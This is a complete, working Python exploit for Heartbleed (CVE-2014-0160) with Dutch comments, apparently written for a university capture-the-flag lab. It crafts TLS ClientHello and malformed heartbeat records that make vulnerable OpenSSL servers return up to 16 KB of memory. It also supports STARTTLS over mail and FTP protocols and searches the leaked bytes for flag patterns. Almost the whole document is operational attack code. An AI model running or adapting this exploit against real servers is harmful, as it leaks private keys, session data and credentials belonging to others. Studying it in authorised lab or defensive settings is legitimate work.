#!/usr/bin/env python3
"""
heartbleed.py - CVE-2014-0160. Lekt servergeheugen via de TLS heartbeat-extensie.
Geen externe libs.

Gebruik:  python3 heartbleed.py HOST PORT        (bv. cns-test.idlab.uantwerpen.be 50021)
Handig:   python3 heartbleed.py HOST PORT -v     (laat per stap zien wat de server doet)
Opties:   --leaks N (default 30), --tls 1.0|1.1|1.2|auto (default auto = alle drie),
          --regex, --hex, --starttls smtp|imap|pop3|ftp, --timeout S

Hoe: de heartbeat (RFC 6520) laat je zeggen "echo N bytes terug". Een kwetsbare
OpenSSL (<1.0.1g) checkt N niet tegen de echte payload-lengte -> hij stuurt N bytes
uit zijn geheugen terug (sleutels, requests, de flag). We vragen N=16384, payload leeg.
"""
import socket, struct, re, time, argparse, random
VER = {"1.0": b"\x03\x01", "1.1": b"\x03\x02", "1.2": b"\x03\x03"}
ALERT = {0:"close_notify",40:"handshake_failure",46:"certificate_unknown",
         70:"protocol_version",80:"internal_error",112:"unrecognized_name"}
SUITES = [0xc014,0xc00a,0xc022,0xc021,0x0039,0x0038,0x0088,0x0087,0xc00f,0xc005,
          0x0035,0x0084,0xc012,0xc008,0xc01c,0xc01b,0x0016,0x0013,0xc00d,0xc003,
          0x000a,0xc013,0xc009,0xc01f,0xc01e,0x0033,0x0032,0x009a,0x0099,0x0045,
          0x0044,0xc00e,0xc004,0x002f,0x0096,0x0041,0xc011,0xc007,0xc00c,0xc002,
          0x0005,0x0004,0x0015,0x0012,0x0009,0x0014,0x0011,0x0008,0x0006,0x0003,0x00ff]

def ext(t, data): return struct.pack(">H", t) + struct.pack(">H", len(data)) + data
def client_hello(ver, host):
    v = VER[ver]
    suites = b"".join(struct.pack(">H", x) for x in SUITES)
    body = v + bytes(random.getrandbits(8) for _ in range(32)) + b"\x00"
    body += struct.pack(">H", len(suites)) + suites + b"\x01\x00"
    hn = host.encode()
    sni = ext(0x0000, struct.pack(">H", len(hn)+3) + b"\x00" + struct.pack(">H", len(hn)) + hn)
    groups = ext(0x000a, struct.pack(">H", 8) + bytes.fromhex("0017001800190015"))
    points = ext(0x000b, b"\x01\x00")
    ticket = ext(0x0023, b"")
    hb = ext(0x000f, b"\x01")                      # heartbeat: peer_allowed_to_send
    exts = sni + groups + points + ticket + hb
    body += struct.pack(">H", len(exts)) + exts
    hs = b"\x01" + struct.pack(">I", len(body))[1:] + body
    return b"\x16" + v + struct.pack(">H", len(hs)) + hs

def heartbeat(ver, n):
    m = b"\x01" + struct.pack(">H", n)
    return b"\x18" + VER[ver] + struct.pack(">H", len(m)) + m

def recv_all(s, n):
    b = b""
    while len(b) < n:
        try: d = s.recv(n - len(b))
        except socket.timeout: break
        if not d: break
        b += d
    return b
def recv_record(s):
    h = recv_all(s, 5)
    if len(h) < 5: return None, None, b""
    return h[0], h[1:3], recv_all(s, struct.unpack(">H", h[3:5])[0])

def starttls(s, proto):
    r = lambda: s.recv(4096)
    cmds = {"smtp":[b"EHLO x\r\n",b"STARTTLS\r\n"], "imap":[b"a STARTTLS\r\n"],
            "pop3":[b"STLS\r\n"], "ftp":[b"AUTH TLS\r\n"]}
    r()
    for c in cmds[proto]: s.sendall(c); r()

def leak_once(host, port, ver, hb_len, st, timeout, vb):
    s = socket.create_connection((host, port), timeout=timeout); s.settimeout(timeout)
    if st: starttls(s, st)
    s.sendall(client_hello(ver, host))
    got_sh = False; t = time.time()
    while time.time() - t < timeout:
        typ, _, pay = recv_record(s)
        if typ is None: break
        if vb: print(f"    <- record type {typ} len {len(pay)}")
        if typ == 22 and pay:
            if pay[0] == 2: got_sh = True
            if pay[0] == 14: break                 # ServerHelloDone
        if typ == 21:                              # Alert tijdens handshake
            desc = pay[1] if len(pay) >= 2 else -1
            if vb: print(f"    <- ALERT desc {desc} ({ALERT.get(desc,'?')})")
            s.close(); return ("alert", desc)
    s.sendall(heartbeat(ver, hb_len))
    typ, _, pay = recv_record(s)
    s.close()
    if typ == 24: return ("leak", pay)
    if typ == 21: return ("alert", pay[1] if len(pay) >= 2 else -1)   # alert na hb = gepatcht
    return ("none", got_sh)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host"); ap.add_argument("port", type=int)
    ap.add_argument("--leaks", type=int, default=30)
    ap.add_argument("--tls", default="auto")
    ap.add_argument("--hb-len", type=lambda x: int(x, 0), default=0x4000)
    ap.add_argument("--regex", default=r"cns\{[^}]*\}|CTF\{[^}]*\}|flag\{[^}]*\}")
    ap.add_argument("--starttls", choices=["smtp","imap","pop3","ftp"])
    ap.add_argument("--hex", action="store_true")
    ap.add_argument("-v", "--verbose", action="store_true")
    ap.add_argument("--timeout", type=float, default=6)
    a = ap.parse_args()
    versions = [a.tls] if a.tls in VER else ["1.2","1.1","1.0"]
    seen = b""
    for i in range(a.leaks):
        for ver in versions:
            try:
                kind, data = leak_once(a.host, a.port, ver, a.hb_len, a.starttls, a.timeout, a.verbose)
            except Exception as ex:
                print(f"[{i}/{ver}] fout: {ex}"); continue
            if kind == "leak":
                print(f"[{i}/TLS{ver}] gelekt: {len(data)} bytes  <-- KWETSBAAR")
                seen += data
                if a.hex:
                    for j in range(0, min(len(data), 160), 16):
                        c = data[j:j+16]
                        print("   %04x  %-47s %s" % (j, c.hex(" "),
                              "".join(chr(x) if 32 <= x < 127 else "." for x in c)))
                m = re.search(a.regex.encode(), seen)
                if m: print("\n[+] FLAG:", m.group(0).decode()); return
                break
            elif kind == "alert":
                if a.verbose: print(f"[{i}/TLS{ver}] alert {data} ({ALERT.get(data,'?')})")
            else:
                if a.verbose: print(f"[{i}/TLS{ver}] geen heartbeat-respons (ServerHello gezien: {data})")
    print("\n[-] geen flag. Zie je 'gelekt: ... bytes'? Dan is hij kwetsbaar: verhoog --leaks.")
    print("    Alleen alerts / geen respons? Draai met -v en stuur de output door.")

if __name__ == "__main__": main()
